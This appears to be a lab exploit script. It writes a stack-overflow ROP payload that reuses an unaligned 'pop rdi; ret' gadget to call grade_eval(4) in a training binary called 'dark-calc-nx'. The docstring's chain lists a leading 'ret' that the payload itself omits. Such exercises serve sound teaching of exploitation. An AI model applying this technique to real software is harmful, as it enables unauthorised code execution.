#!/usr/bin/env python3
"""Task: ROP against dark-calc-nx (NX + ASLR enabled, non-PIE).

Attack outline
--------------
* `dark-calc-nx` is a non-PIE binary: the `.text` segment always lives at
  fixed addresses, so even though the stack address is randomized (ASLR),
  code addresses remain constant.

* We overflow `input()`'s buffer and drive a short ROP chain that calls
  `grade_eval(4)`, which prints "Hope A will be your grade!".

* The gadget `pop rdi; ret` (5f c3) lives *unaligned* at 0x401a33, inside
  the standard `pop r15; ret` of `__libc_csu_init`:

      401a32:  41 5f   pop r15
      401a34:  c3      ret
      -------------------------
      401a33:  5f      pop rdi
      401a34:  c3      ret

  `grade_eval` is at 0x401978.

ROP chain
---------
    ret -> pop rdi; ret -> 4 -> grade_eval
"""

import sys

POP_RDI_RET = 0x401A33
GRADE_EVAL = 0x401978

payload = (
    b"A" * 24                       # 16-byte `expression` + 8-byte saved rbp
    + POP_RDI_RET.to_bytes(8, "little")
    + (4).to_bytes(8, "little")     # rdi = 4
    + GRADE_EVAL.to_bytes(8, "little")
)

sys.stdout.buffer.write(payload + b"\n")
